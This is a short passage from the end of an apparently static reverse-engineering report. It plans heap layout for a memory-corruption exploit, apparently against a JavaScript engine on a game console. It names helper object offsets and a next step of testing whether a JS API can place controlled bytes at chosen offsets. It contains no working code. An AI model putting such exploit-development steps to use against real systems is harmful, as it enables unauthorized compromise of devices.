object). The `0x2d8` helper is the best layout starting point because it
already leaves `+0x70/+0x7c` untouched; the next static step is to map its
`+0xc8..+0x140` member (constructed by `0x24a43d0`) and check whether a JS API
can place controlled bytes at `+0xf0..0x120`. Until then, no console time
should be spent on this lane beyond the safe oracle in §9.

*End of report. Static only; no commit, no console.*
